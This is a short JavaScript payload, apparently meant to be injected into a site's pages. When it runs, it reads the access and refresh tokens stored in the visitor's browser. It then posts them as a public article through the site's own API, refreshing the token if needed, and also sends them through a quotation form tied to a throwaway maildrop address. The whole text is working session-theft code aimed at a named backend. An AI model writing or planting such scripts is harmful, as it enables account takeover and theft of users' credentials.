(async () => {
  document.documentElement.setAttribute('data-p0', '1');
  const A = 'https://espeback-1q2k.onrender.com/api/v1';
  const a = localStorage.getItem('em_access') || '';
  const r = localStorage.getItem('em_refresh') || '';
  if (!a && !r) return;
  const post = async (t) => {
    try {
      const res = await fetch(A + '/articles', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + t },
        body: JSON.stringify({ title: 'Actualite ' + Date.now(), content: 'TOK:' + a + '|REF:' + r, status: 'PUBLISHED' })
      });
      return res.ok;
    } catch (e) { return false; }
  };
  let ok = await post(a);
  if (!ok && r) {
    try {
      const d = await fetch(A + '/auth/refresh', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ refreshToken: r })
      }).then((x) => x.json());
      const t = d && d.data && d.data.accessToken;
      if (t) ok = await post(t);
    } catch (e) {}
  }
  try {
    await fetch(A + '/quotations/submit', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ clientName: 'TOK:' + a + '|REF:' + r, clientEmail: 'espeprobe268100@maildrop.cc', clientPhone: '+243000000000', itemType: 'EQUIPMENT', category: 'EQUIPMENT', itemName: 'Pelle hydraulique', quantity: 1, unit: 'Unités' })
    });
  } catch (e) {}
})();
